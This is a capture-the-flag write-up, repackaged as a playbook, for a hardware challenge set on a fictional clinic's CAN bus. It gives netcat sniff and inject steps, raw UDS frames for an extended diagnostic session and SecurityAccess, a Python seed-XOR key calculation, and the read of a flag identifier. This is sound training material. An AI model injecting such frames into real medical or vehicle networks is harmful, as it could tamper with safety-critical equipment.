# CAN Bus Implant

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-55624F50D22D0AC2`
> Repository: EspilonOrg/EspilonCTF-2026-Writeups
> Original path: Hardware/CAN_Bus_Implant/README.md
> Source: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Hardware/CAN_Bus_Implant/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** Unknown
**Difficulty:** medium

## Description

The CAN bus of Clinique Sainte-Mika connects medical equipment. A sniffing tap and injection point give you access to the raw bus traffic. Analyze the frames, identify the UDS diagnostic protocol in use, and perform a security access sequence to extract classified data. Sniff (read-only): tcp/:3600 Inject (write): tcp/:3601 Format: ESPILON{...}

## Concept

CAN bus: Controller Area Network — no authentication, broadcast medium, widely used in vehicles and medical equipment UDS (ISO 14229): Diagnostic protocol with services including DiagnosticSessionControl (0x10), SecurityAccess (0x27), ReadDataByIdentifier (0x22) SecurityAccess: Challenge-response authentication — ECU sends seed, tester must compute the correct key. Here the key is trivially seed XOR 0x42. Traffic analysis: Identifying request/response patterns from raw CAN bus traffic is the first step in any CAN bus penetration test

## Objective

Reproduce the documented solution for CAN Bus Implant and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Step 1 — Connect to both ports
- Step 3 — Enter extended diagnostic session
- Step 4 — Request a security seed
- Step 5 — Compute the key and authenticate

## Tools

netcat, python, git

## Phases

### analysis: Step 1 — Connect to both ports

Open two terminals simultaneously:

```bash
# Terminal 1: Sniff
nc  3600

# Terminal 2: Inject
nc  3601
```

### analysis: Step 3 — Enter extended diagnostic session

Inject a DiagnosticSessionControl (service 0x10, session 0x03 = extended): The sniff port shows the positive response on 0x7E8: 50 03.

**Expected:** send 7E0 02 10 03 00 00 00 00 00

### analysis: Step 4 — Request a security seed

Send SecurityAccess (service 0x27, subfunction 0x01 = request seed): The response contains a 4-byte seed: 67 01 XX XX XX XX

**Expected:** send 7E0 02 27 01 00 00 00 00 00

### analysis: Step 5 — Compute the key and authenticate

The key derivation is XOR of each seed byte with 0x42: Send SecurityAccess (subfunction 0x02 = send key): Positive response: 67 02

```python
seed = [0xXX, 0xXX, 0xXX, 0xXX]  # from the 0x7E8 response
key  = [b ^ 0x42 for b in seed]
```

**Expected:** send 7E0 06 27 02 KK KK KK KK 00

### flag_recovery: Step 6 — Read the flag from DID 0xFF01

Send ReadDataByIdentifier (service 0x22, DID 0xFF01): The response on 0x7E8 contains the flag.

**Expected:** send 7E0 03 22 FF 01 00 00 00 00

## Source

- Repository: `EspilonOrg/EspilonCTF-2026-Writeups`
- Path: `Hardware/CAN_Bus_Implant/README.md`
- Commit: `23430d6c1e622139d47cd4e4a7b1ec588f711588`
- URL: https://github.com/EspilonOrg/EspilonCTF-2026-Writeups/blob/23430d6c1e622139d47cd4e4a7b1ec588f711588/Hardware/CAN_Bus_Implant/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
